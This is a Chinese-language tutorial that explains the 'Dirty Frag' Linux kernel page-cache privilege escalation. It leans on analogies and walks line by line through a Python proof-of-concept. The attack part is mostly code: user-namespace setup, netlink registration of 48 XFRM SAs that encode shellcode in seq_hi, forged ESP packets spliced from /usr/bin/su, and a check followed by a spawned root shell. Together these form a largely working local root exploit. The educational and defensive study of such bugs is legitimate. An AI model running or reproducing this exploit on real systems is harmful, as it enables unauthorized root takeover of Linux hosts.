# Dirty Frag 新手入门指南：从零理解内核页缓存提权

> **阅读对象**：对 Linux 内核安全感兴趣的同学，不需要内核开发经验
> **配套代码**：[dirty_frag_exp.py](../poc/dirty_frag_exp.py)（Python 3，仅 ESP 变体）
> **深入学习**：理解本文后，建议继续阅读 [exploit-walkthrough.md](exploit-walkthrough.md)

---

## 第零章：你需要的前置知识

别急着一头扎进漏洞细节。先花几分钟弄清楚几个关键概念，后面的内容就会顺畅很多。
每个概念我会给出三个层次：一句话定义、一个生活中的类比、以及它和这个漏洞的关系。

### 0.1 什么是页缓存 (Page Cache)

**一句话定义**：页缓存是内核在内存中保存文件内容副本的机制，避免每次读写文件都要访问磁盘。

**生活类比**：想象你在一个图书馆里做研究。图书馆有一台公共复印机（磁盘），但每次复印都要排队等很久。管理员很聪明，在复印机旁边放了一个暂存区。第一次有人复印某页内容时，管理员就把复印件留在暂存区里。下一个人需要同一页的时候，直接从暂存区拿就行，不用再去排队复印了。

这个暂存区就是页缓存。程序 `read()` 一个文件时，内核先看页缓存里有没有。有就直接返回，没有才去磁盘读，读完顺便放一份到页缓存里。`write()` 也一样，先写到页缓存，找个合适的时机再写回磁盘（这叫"写回"，writeback）。

**与漏洞的关联**：Dirty Frag 不修改磁盘上的文件，而是直接篡改页缓存里的内容。程序下次从页缓存读取该文件时，拿到的就是被篡改的数据。

### 0.2 什么是 splice

**一句话定义**：`splice()` 是 Linux 的一个系统调用，可以在文件描述符之间零拷贝地传输数据，数据全程不经过用户空间。

**生活类比**：假设你要把书架上某页纸的内容装进信封寄出去。普通做法是：先把那页纸上的字抄到一张便签纸上（用户空间缓冲区），再把便签纸塞进信封。splice 做的事情更直接：直接把书架上的那页纸撕下来塞进信封，省掉了中间手抄的步骤。

关键点在于，这页纸虽然被"寄走了"，但书架上关于这页纸的记录（页缓存）还在。而且 splice 传过去的不是抄本，是原件的引用。

**与漏洞的关联**：exploit 用 splice 把 `/usr/bin/su` 文件在页缓存中的页面直接传给网络套接字。内核网络栈拿到这个页面时，以为它是普通的数据缓冲区，就放心地在上面做加密操作了。但这个页面同时也是页缓存的一部分，加密的写入操作直接改了文件内容。

### 0.3 什么是 sk_buff (skb)

**一句话定义**：`sk_buff`（常简写为 skb）是 Linux 内核网络子系统用来表示一个网络数据包的数据结构。

**生活类比**：把 skb 想象成一个快递包裹。包裹本身有一张运单（skb 的头部信息，记录了源地址、目的地址、协议类型等），运单下面挂着实际的物品。快递公司（内核网络栈）只看运单来决定怎么处理包裹，不关心里面的物品具体是什么。

**与漏洞的关联**：内核处理网络数据包时，操作的就是 skb。漏洞的关键在于 skb 里存放数据的方式（frag 结构），下一节马上讲到。

### 0.4 什么是 skb frag

**一句话定义**：skb frag 是 skb 中存放实际数据的一种方式，通过引用（指向）外部的内存页面来承载数据，而不是把数据复制到 skb 自带的线性缓冲区里。

**生活类比**：继续用快递包裹类比。skb 里面有一个"物品清单"（`skb_shared_info->frags[]` 数组）。清单上的每一行不是物品本身，而是写着"物品在 X 仓库的 Y 号货架"。实际的物品还在仓库里，清单只是告诉你去哪里找。

```
skb 结构（简化）:

┌──────────────────────────┐
│  skb 头部信息（运单）      │  ← 源/目的地址、协议等
├──────────────────────────┤
│  线性数据区（head）        │  ← 小数据直接放这里
├──────────────────────────┤
│  frags[] 数组（物品清单）  │
│    frags[0]: 页面指针 → [───┼──→ 某个内存页面（实际数据）
│    frags[1]: 页面指针 →     │
│    ...                      │
└──────────────────────────┘
```

正常情况下，frags 指向的页面是内核为这个网络包专门分配的临时缓冲区。但如果数据是通过 splice 传过来的，frags 指向的可能就是一个页缓存页面。

**与漏洞的关联**：内核对 frag 中的数据做加密时，没检查这个页面到底是不是临时的。如果 frag 恰好指向了一个页缓存页面，加密操作就直接改了文件。这就是"Dirty Frag"这个名字的由来，frag = frag(ment)，脏的是 frag。

### 0.5 什么是管道 (Pipe)

**一句话定义**：管道是 Linux 中一种进程间通信机制，创建一对文件描述符，一个用来写、一个用来读，数据先进先出。

**生活类比**：想象两根管子连在一起。你从一头倒水进去（`write()`），另一个人从另一头接水（`read()`）。管道是一个缓冲区，写入的数据在里面排队等着被读走。跟普通的文件描述符一样，管道也能传给 `splice()`。

在 exploit 中，管道充当了一个"中转站"。先把 ESP 包头（手工构造的假数据）写进管道，再把文件内容 splice 进管道，最后把管道里的所有内容 splice 到网络套接字。这样，包头和文件数据就拼成了一个完整的网络包，送进了内核。

```
                          管道（中转站）
                      ┌──────────────────┐
vmsplice(ESP 包头) ──→│ [ESP包头 | 文件]  │──→ splice(→ UDP socket)
                      └──────────────────┘
splice(文件 → pipe) ──→↑
```

**与漏洞的关联**：管道是 splice 传输链条中的中间环节，负责把页缓存页面传递给网络套接字。

### 0.6 什么是用户命名空间 (User Namespace)

**一句话定义**：用户命名空间是 Linux 提供的一种隔离机制，允许普通用户在一个独立的"平行宇宙"里拥有 root 权限。

**生活类比**：想象一个平行宇宙。在这个宇宙里，你是皇帝，拥有至高无上的权力。但在真正的现实世界里，你还是个普通人。关键是，平行宇宙里的一些"资源"（比如网络配置）和现实世界是共享的。你在平行宇宙里做的某些操作，会影响现实世界。

技术上，`unshare(CLONE_NEWUSER | CLONE_NEWNET)` 创建一个新的用户命名空间和网络命名空间。在新命名空间里，你的 UID 被映射为 0（root），拥有了 `CAP_NET_ADMIN` 等能力。但很多全局资源（比如页缓存）是所有命名空间共享的。

```python
# dirty_frag_exp.py 第 101-107 行
def _setup_userns():
    uid, gid = os.getuid(), os.getgid()
    sys_unshare(CLONE_NEWUSER | CLONE_NEWNET)   # 创建"平行宇宙"
    # 在新命名空间里，把自己映射为 root
    with open("/proc/self/uid_map", 'w') as f:
        f.write(f"0 {uid} 1")                    # 新宇宙的 uid 0 = 真实的 uid
```

**与漏洞的关联**：ESP 变体需要 `CAP_NET_ADMIN` 来注册 XFRM SA（加密通道配置），普通用户没有这个权限。通过用户命名空间，普通用户可以在新命名空间里获取这个能力。而页缓存是全局共享的，在新命名空间里修改页缓存，父命名空间也受影响。

### 0.7 什么是 XFRM/ESP

**一句话定义**：XFRM 是 Linux 内核的 IPsec 框架，ESP (Encapsulating Security Payload) 是 IPsec 的加密协议，负责对网络数据包进行加密和认证。

**生活类比**：ESP 就像是一个加密信封。你写了一封信，塞进这个加密信封里，信封上写着"只有持有特定钥匙（SA）的人才能拆开"。内核收到这种信封时，会自动寻找对应的钥匙来解密。关键点：解密过程涉及对数据做"原地修改"（先解密，再验证完整性），正常情况下这是安全的，因为被修改的只是临时的网络缓冲区。

XFRM SA (Security Association) 是一套加密参数，包括加密算法、密钥、序列号等。注册一个 SA 就等于告诉内核："如果收到 SPI 编号是 X 的 ESP 包，用这套参数来解密。"

```
内核收到 ESP 包:
  "这个包的 SPI 是 0xDEADBE10"
   → 查找 SA 表 → 找到匹配的 SA
   → 用 SA 的算法和密钥解密
   → 验证完整性
```

**与漏洞的关联**：exploit 注册了 48 个 SA，每个 SA 携带不同的 SPI 和一个攻击者控制的 `seq_hi` 值。然后发送伪造的 ESP 包，触发内核的解密流程。解密过程中，`seq_hi` 被写入 frag 指向的页缓存页面。伪造的密文通不过完整性校验，但写入操作在校验之前就完成了，而且不会回滚。

### 0.8 什么是 SUID

**一句话定义**：SUID (Set User ID) 是 Linux 文件权限的一个特殊标志，设置了 SUID 的可执行文件在运行时，进程的有效 UID 变为文件所有者的 UID，而不是执行者的 UID。

**生活类比**：想象一扇门，门上贴着一张特殊的通行证。通行证写着"不管你是谁，只要你用这扇门，就临时拥有门主人的权限"。`/usr/bin/su` 就是这样一个有通行证的程序，它的文件所有者是 root，设置了 SUID 标志。所以任何用户运行 `su` 时，进程都以 root 身份运行。

```
$ ls -l /usr/bin/su
-rwsr-xr-x 1 root root 67832 ... /usr/bin/su
   ↑
   's' 表示 SUID 标志已设置
```

**与漏洞的关联**：exploit 选择 `/usr/bin/su` 作为攻击目标，因为它有 SUID 标志且属于 root。exploit 把 `su` 的页缓存内容替换成一个恶意的 ELF 程序（shellcode），这个程序会设置 UID 为 0 然后启动一个 shell。因为 `su` 有 SUID 标志，内核加载它时会以 root 身份执行，于是恶意 shellcode 就以 root 权限运行了。

---

## 第一章：漏洞一句话

如果只能用一句话解释这个漏洞，那就是：

> **内核对网络数据包做加密时，没检查数据是从哪里来的。如果数据恰好来自页缓存（通过 splice），加密的写入操作就直接改了文件内容。**

用一个图来表示这个 bug 类：

```
  正常情况（安全）:

  skb frag → [临时缓冲区页面]  ← 内核分配的，随便改
                  │
                  │ 加密操作写入
                  ▼
              [临时页面被修改]    ← 无所谓，不影响任何人


  被利用的情况（危险）:

  skb frag → [页缓存页面]      ← 来自 splice，是 /usr/bin/su 的内容！
                  │
                  │ 加密操作写入
                  ▼
              [页缓存被修改]     ← /usr/bin/su 的内容被篡改了！
```

漏洞的核心问题可以用一个条件判断来概括：

```c
// 内核 esp4.c 中的代码（简化）
if (!skb_has_frag_list(skb)) {
    // 跳过 "复制一份再改" 的步骤
    // 直接在原始 frag 页面上做加密
    goto skip_cow;
}
```

这段代码只检查了"skb 有没有碎片列表"，没检查"frag 页面是不是共享的（来自页缓存）"。这就好比保安只检查了你有没有背包（frag_list），没检查你背包里的东西是不是从图书馆借出来的（页缓存）。

---

## 第二章：数据流全图解

下面这张图展示了 exploit 的完整数据流。从用户空间的操作开始，到内核修改页缓存为止。

```
╔══════════════════════════════════════════════════════════════════════╗
║                  Dirty Frag ESP 变体：完整数据流                      ║
╚══════════════════════════════════════════════════════════════════════╝


  ┌─────────────────────┐
  │ 文件: /usr/bin/su    │    ← 目标文件，SUID root
  │ (磁盘上的原始内容)    │
  └─────────┬───────────┘
            │  ① open() + read()
            │  内核将文件内容加载到页缓存
            ▼
  ┌─────────────────────┐
  │ 页缓存 (page cache)  │    ← 文件内容在内存中的副本
  │ 包含 su 的字节       │       所有进程共享这一份
  └─────────┬───────────┘
            │  ② splice(fd_su, offset, pipe_write, ...)
            │  splice 把页缓存页面的"引用"放入管道
            │  注意：不是复制数据，是传递页面指针！
            ▼
  ┌─────────────────────┐
  │ 管道 (pipe)          │    ← 中转站
  │ [ESP包头(24B)]       │       ← vmsplice 写入的伪造包头
  │ [页缓存页面引用(16B)] │       ← splice 写入的文件数据
  └─────────┬───────────┘
            │  ③ splice(pipe_read, udp_socket, ...)
            │  splice_to_socket() 自动设置 MSG_SPLICE_PAGES
            │  页缓存页面被原样植入 skb frag
            ▼
  ┌─────────────────────┐
  │ sk_buff (skb)        │    ← 内核的网络数据包
  │                     │
  │ linear area:        │    ← ESP 包头（SPI + 序列号 + 伪造IV/密文）
  │ [24 字节]           │
  │                     │
  │ frags[0]:           │    ← 指向页缓存页面！
  │ page → 页缓存页面    │       内核以为这是临时缓冲区
  │ off=0, len=16       │       实际上是 /usr/bin/su 的文件内容
  └─────────┬───────────┘
            │  ④ 内核接收 UDP 包（端口 4500）
            │  UDP_ENCAP_ESPINUDP 触发 ESP 处理路径
            │  xfrm4_udp_encap_rcv() → xfrm_input() → esp_input()
            ▼
  ┌─────────────────────┐
  │ esp_input()         │    ← ESP 解密入口
  │                     │
  │ 检查: skb 是 clone?  │    → 不是
  │ 检查: 有 frag_list?  │    → 没有
  │                     │
  │ 结论: 跳过 COW！     │    ← BUG！没检查 frag 页面是否来自页缓存
  │ goto skip_cow;      │
  └─────────┬───────────┘
            │  ⑤ crypto_authenc_esn_decrypt()
            │  authencesn 在解密过程中执行一个 "暂存写入"
            │  scatterwalk_map_and_copy(seq_hi, dst, ..., 4, 1)
            │  将 SA 的 seq_hi（4 字节）写入 frag 指向的页面
            ▼
  ┌─────────────────────┐
  │ 页缓存被污染！       │    ← /usr/bin/su 在内存中的内容被改了
  │                     │
  │ 写入的 4 字节来自    │       seq_hi 是攻击者注册 SA 时指定的
  │ SA 的 seq_hi 字段    │       完全可控！
  │                     │
  │ HMAC 校验随后失败    │       但写入不会回滚
  │ 包被丢弃             │       损害已经造成
  └─────────────────────┘
            │
            │  ⑥ 重复 48 次，每次写入 4 字节
            │  48 × 4B = 192 字节 ELF shellcode
            │  覆盖 /usr/bin/su 的开头
            ▼
  ┌─────────────────────┐
  │ 执行 /usr/bin/su     │    ← 内核从页缓存加载（已被篡改）
  │ SUID root → UID 0   │       shellcode 运行：setgid(0)+setuid(0)
  │ → root shell!       │       +execve("/bin/sh")
  └─────────────────────┘
```

**关键理解点**：

整个过程最核心的一步是第 ②③ 步。splice 本来是为了高效传输数据而设计的，它避免了一次无意义的数据拷贝。但问题在于，当 splice 把页缓存页面传给网络栈后，网络栈不知道这个页面的真实身份。它只知道"这是 skb frag 里的数据，我可以安全地在上面做加密操作"。但实际上，这个页面同时还是 `/usr/bin/su` 文件在内存中的缓存副本，对它的修改会直接影响所有读取该文件的进程。

---

## 第三章：逐步拆解 ESP 变体

ESP 变体的 exploit 可以分成 6 个阶段。每个阶段我会解释目标、原理、对应的代码、和一个日常类比。

### 阶段 1：创建命名空间

**目标**：获取 `CAP_NET_ADMIN` 能力，以便注册 XFRM SA。

**原理**：注册 XFRM SA 需要修改内核的网络配置（添加安全关联），这需要 `CAP_NET_ADMIN` 权限。普通用户没有这个权限，但 Linux 允许普通用户创建新的用户命名空间。在新的用户命名空间里，当前用户被映射为 root（UID 0），自动拥有所有 capabilities，包括 `CAP_NET_ADMIN`。

同时需要创建新的网络命名空间（`CLONE_NEWNET`），因为 XFRM SA 是全局资源，不能在主命名空间里随便注册会被注意到的 SA。

```python
# dirty_frag_exp.py 第 101-107 行
def _setup_userns():
    uid, gid = os.getuid(), os.getgid()
    sys_unshare(CLONE_NEWUSER | CLONE_NEWNET)     # 创建新的用户+网络命名空间
    with open("/proc/self/setgroups", 'w') as f:
        f.write("deny")                           # 禁止 setgroups
    with open("/proc/self/uid_map", 'w') as f:
        f.write(f"0 {uid} 1")                     # 新空间里 uid 0 → 真实 uid
    with open("/proc/self/gid_map", 'w') as f:
        f.write(f"0 {gid} 1")                     # 新空间里 gid 0 → 真实 gid
    _ifup_lo()                                    # 启用回环接口
```

还需要启用回环接口（`_ifup_lo()`），因为 ESP 数据包在本地 127.0.0.1 上收发，需要 loopback 网卡工作。

**类比**：你在公司里是个普通员工，没有权限修改大楼的网络配置。但你发现公司有一个政策：任何员工都可以申请一间独立的"小办公室"，在这个小办公室里你拥有完全的管理权。于是你申请了一间小办公室，在里面配置了你需要的网络规则。关键是，小办公室虽然和主楼是分开管理的，但它和主楼共享同一面"告示板"（页缓存）。

### 阶段 2：注册 48 个 XFRM SA

**目标**：向内核注册 48 个不同的 SA，每个 SA 携带一个攻击者控制的 4 字节值（`seq_hi`），这个值最终会被写入页缓存。

**原理**：SA (Security Association) 是 ESP 加密通道的配置信息，包括 SPI（标识符）、加密算法、密钥、序列号状态等。当内核收到一个 ESP 包时，会根据包头的 SPI 值查找匹配的 SA，然后用 SA 的参数来解密。

每个 SA 的 `seq_hi` 字段在注册时通过 `XFRMA_REPLAY_ESN_VAL` netlink 属性设置。exploit 把 192 字节的 ELF shellcode 拆成 48 个 4 字节块，每个块对应一个 SA 的 `seq_hi`：

```python
# dirty_frag_exp.py 第 230-244 行
def _corrupt_su():
    _setup_userns()
    time.sleep(0.1)
    # 第一步：注册 48 个 SA
    for i in range(PAYLOAD_LEN // 4):                    # PAYLOAD_LEN = 192
        spi = 0xDEADBE10 + i                              # SPI: 0xDEADBE10 到 0xDEADBE3F
        sq = ((SHELL_ELF[i*4] << 24) |                    # 将 shellcode 的 4 字节
              (SHELL_ELF[i*4+1] << 16) |                  # 拼成大端序的 32 位整数
              (SHELL_ELF[i*4+2] << 8) |
              SHELL_ELF[i*4+3])
        if not _add_xfrm_sa(spi, sq):                     # 注册 SA，seq_hi = sq
            return False
```

每个 SA 的参数包括：
* 认证算法：`hmac(sha256)`，密钥 256 位
* 加密算法：`cbc(aes)`，密钥 128 位
* ESN 模式（扩展序列号），UDP 封装端口 4500
* 来源/目的地址：127.0.0.1（本地回环）

这些算法参数的具体内容不重要，因为 exploit 发送的是伪造的密文，HMAC 校验一定会失败。关键是校验失败之前，4 字节的 `seq_hi` 已经写入了页缓存，而且内核不会回滚这次写入。

**类比**：你准备了 48 把钥匙（SA），每把钥匙上都刻了一个特定的编号（SPI）和一个"副作用标记"（seq_hi）。你把这 48 把钥匙都交给保安（内核），告诉他"如果收到使用这些钥匙的信封，按照钥匙上的参数来处理"。

### 阶段 3：构造伪造 ESP 包

**目标**：构造一个 24 字节的 ESP 包头，配合 16 字节的文件数据，组成一个 40 字节的伪造 ESP 数据包。

**原理**：ESP 包头包含三个字段：SPI（4 字节，标识使用哪个 SA）、序列号（4 字节）、IV+密文（16 字节）。exploit 不需要构造合法的密文，因为密文反正通不过 HMAC 校验。它只需要 SPI 和序列号匹配某个已注册的 SA 就够了。

```python
# dirty_frag_exp.py 第 219 行
hdr = struct.pack('>II', spi, SEQ_VAL) + b'\xCC' * 16
#      ↑ SPI (4B)     ↑ 序列号 (4B)  ↑ IV+密文 (16B, 假的)
```

SPI 告诉内核用哪个 SA 来处理，SEQ_VAL（200）是一个合法的序列号。后面的 16 字节全是 `0xCC`，无所谓是什么内容。

**类比**：你伪造了一个信封，信封上写着"收件人编号 0xDEADBE10"（SPI），里面塞了一堆废纸（伪造密文）。保安看到信封上的编号，找到对应的钥匙来处理。虽然最终会发现信封里的东西是假的（HMAC 校验失败），但处理过程中已经造成了副作用（seq_hi 写入页缓存）。

### 阶段 4：splice 注入页缓存

**目标**：通过 vmsplice + splice 的组合操作，把页缓存页面送入内核网络栈。

**原理**：这是整个 exploit 最精妙的一步。操作的顺序是：

1. 用 `os.write()` 把 24 字节的 ESP 包头写入管道的写端
2. 用 `splice()` 把 `/usr/bin/su` 从指定偏移开始的 16 字节 splice 到管道的写端
3. 用 `splice()` 把管道读端的全部 40 字节 splice 到 UDP 套接字

```python
# dirty_frag_exp.py 第 210-228 行
def _do_write(path, offset, spi):
    sk_r = socket.socket(AF_INET, SOCK_DGRAM, 0)           # 接收端 UDP socket
    sk_r.bind(("127.0.0.1", ENC_PORT))                      # 绑定端口 4500
    sk_r.setsockopt(IPPROTO_UDP, UDP_ENCAP,
                    struct.pack('<I', UDP_ENCAP_ESPINUDP))   # 设置 UDP 封装

    sk_s = socket.socket(AF_INET, SOCK_DGRAM, 0)            # 发送端 UDP socket
    sk_s.connect(("127.0.0.1", ENC_PORT))

    fd = os.open(path, os.O_RDONLY)                          # 打开 /usr/bin/su
    r, w = os.pipe()                                         # 创建管道

    hdr = struct.pack('>II', spi, SEQ_VAL) + b'\xCC' * 16   # ESP 包头
    os.write(w, hdr)                                         # ① 写入包头

    _raw_splice(fd, offset, w, None, 16, 0)                  # ② splice 文件→管道

    try:
        _raw_splice(r, None, sk_s.fileno(), None, 40, 0)    # ③ splice 管道→socket
    except OSError:
        pass                                                 # 可能报错，忽略即可
```

第 ③ 步最关键。`splice_to_socket()` 在内核中会自动设置 `MSG_SPLICE_PAGES` 标志。这个标志告诉内核：不要复制管道里的数据到 skb 的线性区域，而是把管道中的页面直接挂到 skb 的 frags 数组里。

这样一来，skb frag 就直接指向了 `/usr/bin/su` 的页缓存页面。内核完全不知道这个页面"不只是普通缓冲区"。

```
splice 之前:
  skb: linear area = [空]
       frags[] = [空]

splice 之后（MSG_SPLICE_PAGES 生效）:
  skb: linear area = [24B ESP 包头]
       frags[0] = { page: 页缓存页面, off: X, len: 16 }
                             ↑
                             这是 /usr/bin/su 的文件内容！
                             但内核以为这是普通的临时缓冲区
```

**类比**：你把图书馆借来的一页书（页缓存）放进了一个快递包裹（skb）里，但快递员（内核网络栈）以为这页纸是普通的信纸，就在上面乱涂乱画（加密操作）。结果图书馆里的原书也被污染了，因为快递员涂画的其实不是复印件，是原件。

### 阶段 5：触发原地加密

**目标**：让内核对 skb frag 中的数据执行 ESP 解密，从而将 4 字节的 `seq_hi` 写入页缓存。

**原理**：当 UDP 包到达端口 4500 时，内核的接收路径发生了变化。正常的 UDP 包会进入常规接收队列，但设置了 `UDP_ENCAP_ESPINUDP` 的套接字会把包路由到 ESP 处理路径：

```
正常路径:  udp_rcv → udp_queue_rcv_skb → 用户态 recv()
ESP 路径:  udp_rcv → udp_queue_rcv_skb → xfrm4_udp_encap_rcv
           → xfrm_input(spi 查找 SA) → esp_input() → 解密
```

在 `esp_input()` 中，关键的条件分支：

```c
// 内核 net/ipv4/esp4.c（简化）
if (!skb_cloned(skb) && !skb_has_frag_list(skb)) {
    // skip_cow: 不复制数据，直接在原始 frag 上操作
    // BUG: 没检查 frag 页面是否来自页缓存！
    nfrags = skb_shinfo(skb)->nr_frags;
    goto skip_cow;
}
```

跳过 COW (Copy-On-Write) 后，`crypto_authenc_esn_decrypt()` 直接在 frag 页面上执行。解密过程中有一个"暂存写入"操作：

```c
// crypto/authencesn.c（简化）
// 将 seq_hi 的 4 字节写入 dst 缓冲区（即 frag 页面）
scatterwalk_map_and_copy(tmp + 1, dst, assoclen + cryptlen, 4, 1);
//                                      ↑ 写入位置           ↑ 大小  ↑ 1=写入
```

这 4 字节直接写入了 frag 指向的页缓存页面。随后 HMAC 校验失败（因为密文是伪造的），但 seq_hi 的写入**不会被回滚**。

**类比**：保安拆开信封检查内容。检查的过程中，他在旁边的纸上记下了一个编号（seq_hi 写入）。后来发现信是假的（HMAC 失败），保安把信扔掉了，但那个编号已经写在了旁边的那张纸上，保安不会去擦掉它。更糟糕的是，那张"旁边的纸"其实是图书馆的一页珍贵藏书（页缓存）。

### 阶段 6：验证 + 执行

**目标**：确认页缓存已被成功修改，然后执行被篡改的 `/usr/bin/su` 获取 root shell。

**原理**：48 次写入完成后，exploit 检查 `/usr/bin/su` 在页缓存中的内容是否已经被替换为 shellcode。检查方法是读取入口点偏移 0x78 处的前两个字节：

```python
# dirty_frag_exp.py 第 246-256 行
def su_lpe_main():
    pid = os.fork()                          # 在子进程中执行 exploit
    if pid == 0:
        os._exit(0 if _corrupt_su() else 2)  # 子进程：修改页缓存
    _, st = os.waitpid(pid, 0)               # 等待子进程完成
    if os.WEXITSTATUS(st) != 0:
        return False
    fd = os.open(TARGET_SU, os.O_RDONLY)     # 打开 su
    got = os.pread(fd, 2, ENTRY_OFFSET)      # 读取偏移 0x78 处的 2 字节
    os.close(fd)
    return got == bytes([0x31, 0xFF])         # 检查是否是 xor edi, edi 指令
```

为什么在子进程中执行 exploit？因为 `unshare()` 会改变当前进程的命名空间，而父进程需要保持在原始命名空间中执行 `su`。

验证成功后，exploit 通过 PTY（伪终端）执行 `/usr/bin/su`：

```python
# dirty_frag_exp.py 第 371-388 行（main 函数）
def main():
    if os.getuid() == 0:
        os.execvp("/bin/bash", ["bash"])      # 已经是 root，直接 bash

    LOG("running ESP variant ...")
    su_lpe_main()                              # 修改页缓存

    if _su_patched():                          # 验证修改成功
        _run_pty()                             # PTY 桥接到 root shell
        return
```

`_run_pty()` 会 fork 一个子进程，在 PTY 中执行 `su`。因为 `/usr/bin/su` 的页缓存已经被替换为 shellcode，而 `su` 有 SUID root 标志，所以 shellcode 以 root 身份执行，调用 `setgid(0)`、`setuid(0)`、`setgroups(0)`，然后 `execve("/bin/sh")`，最终得到一个 root shell。

**类比**：48 次精心安排的"投递"之后，图书馆里那本重要的通行证手册（`/usr/bin/su`）的内容已经被全部替换。下一个人来查阅这本手册时，翻到的不再是原来的内容，而是你写进去的"直接授予 root 权限"的指令。

---

## 第四章：Python PoC 逐行精讲

现在让我们一行一行地看 Python PoC 代码（`dirty_frag_exp.py`，共 391 行）。我会按函数来讲解，每个函数解释它的作用、关键行的含义、以及一些容易踩的坑。

### 4.1 `_raw_splice()` (第 23-34 行): ctypes 包装器

```python
def _raw_splice(fd_in, off_in, fd_out, off_out, length, flags):
    _libc.splice.restype = ctypes.c_long
    _libc.splice.argtypes = [ctypes.c_int, _loff_t_p, ctypes.c_int, _loff_t_p,
                             ctypes.c_size_t, ctypes.c_int]
    oi = ctypes.c_longlong(off_in) if off_in is not None else None
    oo = ctypes.c_longlong(off_out) if off_out is not None else None
    r = _libc.splice(fd_in, ctypes.byref(oi) if oi is not None else None,
                     fd_out, ctypes.byref(oo) if oo is not None else None,
                     length, flags)
    if r < 0:
        raise OSError(ctypes.get_errno(), os.strerror(ctypes.get_errno()))
    return r
```

**作用**：直接调用 glibc 的 `splice()` 系统调用。

**为什么不直接用 `os.splice()`？** 这是 Python PoC 的一个重要细节。`os.splice()` 在某些 Python 版本中要求 `offset` 参数必须是 `int` 类型，但内核的 splice 系统调用使用的是 `loff_t *`（64 位有符号整数的指针）。当文件偏移量较大时，Python 的 `int` 会被错误地处理，导致 `EINVAL` 错误。通过 ctypes 直接调用 `libc.splice()`，可以精确控制参数类型。

`_loff_t_p` 被定义为 `ctypes.POINTER(ctypes.c_longlong)`，即指向 64 位整数的指针。当 `off_in` 不为 `None` 时，创建一个 `c_longlong` 实例并通过 `ctypes.byref()` 传递指针。当为 `None` 时，传 `NULL`（让内核使用当前文件偏移）。

**对应 C 版本**：exp.c 直接调用 `splice()` 系统调用，没有这个问题。

### 4.2 `sys_unshare()` 和 `_setup_userns()` (第 36-107 行): 命名空间设置

```python
SYS_unshare = 272
CLONE_NEWUSER = 0x10000000; CLONE_NEWNET = 0x40000000

def sys_unshare(flags):
    return _syscall(SYS_unshare, flags)
```

**为什么用 ctypes 而不是 `os.unshare()`？** `os.unshare()` 在某些 Python 版本中不可用或行为不一致。直接通过 `libc.syscall()` 调用 `SYS_unshare`（系统调用号 272，x86_64）更可靠。

```python
def _setup_userns():
    uid, gid = os.getuid(), os.getgid()
    sys_unshare(CLONE_NEWUSER | CLONE_NEWNET)    # 同时创建 user + net 命名空间
    with open("/proc/self/setgroups", 'w') as f:
        f.write("deny")                           # 必须先禁止 setgroups
    with open("/proc/self/uid_map", 'w') as f:
        f.write(f"0 {uid} 1")                     # 映射 uid 0 → 真实 uid
    with open("/proc/self/gid_map", 'w') as f:
        f.write(f"0 {gid} 1")                     # 映射 gid 0 → 真实 gid
    _ifup_lo()                                    # 启用回环接口
```

**顺序很重要**：必须先写 `setgroups` 为 `deny`，然后才能写 `uid_map` 和 `gid_map`。如果顺序不对，内核会拒绝操作。这是内核的安全要求，防止一个用户在新命名空间里使用 `setgroups()` 绕过 ACL。

`_ifup_lo()` 通过 `ioctl(SIOCSIFFLAGS)` 设置 `IFF_UP | IFF_RUNNING` 标志来启用 loopback 网卡。新创建的网络命名空间里所有网卡都是 down 的，需要手动启用。

**对应 C 版本**：exp.c 第 102-128 行的 `setup_userns_netns()`。

### 4.3 `_add_xfrm_sa()` (第 120-208 行): XFRM SA 注册

这是整个 PoC 中最复杂的函数。它构造一个 netlink 消息，通过 `AF_NETLINK` 套接字发送给内核，注册一个 XFRM SA。

```python
def _add_xfrm_sa(spi, seqhi):
    sk = socket.socket(AF_NETLINK, socket.SOCK_RAW, NETLINK_XFRM)
    sk.bind((0, 0))
    buf = bytearray(4096)                          # 分配 4KB 缓冲区
```

**消息结构**：netlink 消息由多个层级的数据结构组成，嵌套在一个连续的缓冲区中。从外到内依次是：

1. **netlink 消息头**（16 字节，偏移 0）：消息长度、类型（`XFRM_MSG_NEWSA`）、标志、序列号
2. **xfrm_usersa_info**（224 字节，偏移 16）：SA 的主体信息
3. **netlink 属性**（TLV 格式，跟在 224 字节之后）：算法参数、封装设置、ESN 重放状态

SA 主体的关键字段：

```python
    # 源/目的地址：127.0.0.1
    lo = struct.unpack("<I", socket.inet_aton("127.0.0.1"))[0]
    struct.pack_into('<I', buf, o + 0, lo)           # sel.daddr
    struct.pack_into('<I', buf, o + 16, lo)          # sel.saddr
    struct.pack_into('<H', buf, o + 40, AF_INET)     # sel.family
    # ...
    struct.pack_into('>I', buf, o + 72, spi)         # id.spi (网络字节序!)
    buf[o + 76] = IPPROTO_ESP                        # id.proto
    # ...
    buf[o + 216] = XFRM_STATE_ESN                    # flags: 启用 ESN
```

注意 SPI 使用大端序（`'>I'`），因为 SPI 在网络协议中是网络字节序。

**算法属性**：

```python
    # 认证算法: hmac(sha256)
    aa = bytearray(72 + 32)
    n = b"hmac(sha256)\0"
    aa[:len(n)] = n
    struct.pack_into('<I', aa, 64, 256)              # alg_key_len = 256 bits
    struct.pack_into('<I', aa, 68, 128)              # alg_trunc_len = 128 bits
    for i in range(32): aa[72+i] = 0xAA             # 密钥内容（无所谓）

    # 加密算法: cbc(aes)
    ea = bytearray(68 + 16)
    n2 = b"cbc(aes)\0"
    ea[:len(n2)] = n2
    struct.pack_into('<I', ea, 64, 128)              # alg_key_len = 128 bits
    for i in range(16): ea[68+i] = 0xBB             # 密钥内容（无所谓）
```

密钥的具体内容不重要，因为 exploit 发送的是伪造密文，HMAC 必然失败。

**ESN 重放状态属性**（最关键的部分）：

```python
    esn = bytearray(28)
    struct.pack_into('<IIIIIII', esn, 0, 1, 0, REPLAY_SEQ, 0, seqhi, 32, 0)
    a = _nl_attr(buf, a, XFRMA_REPLAY_ESN_VAL, bytes(esn))
```

这里的 `seqhi` 就是攻击者控制的 4 字节值。它对应 C 结构体 `xfrm_replay_state_esn` 的第 5 个字段（从 0 开始是第 4 个），即 `seq_hi`。这个值最终会被 authencesn 写入页缓存。

**错误处理**：

```python
    resp = sk.recv(4096)
    # 检查是否有错误
    if struct.unpack_from('<H', resp, 4)[0] == 2:   # NLMSG_ERROR
        err = struct.unpack_from('<i', resp, 16)[0]
        if err != 0:
            # 解析 extended ACK 获取错误详情
            return False
    return True
```

如果 SA 注册失败（比如内核不支持某个算法），函数会解析 netlink 错误消息中的 extended ACK 信息来帮助调试。

**对应 C 版本**：exp.c 第 155-230 行的 `add_xfrm_sa()`。

**常见踩坑**：
* SA 的算法名称必须是内核注册的精确名称（包括 `\0` 结尾），如 `"hmac(sha256)\0"`
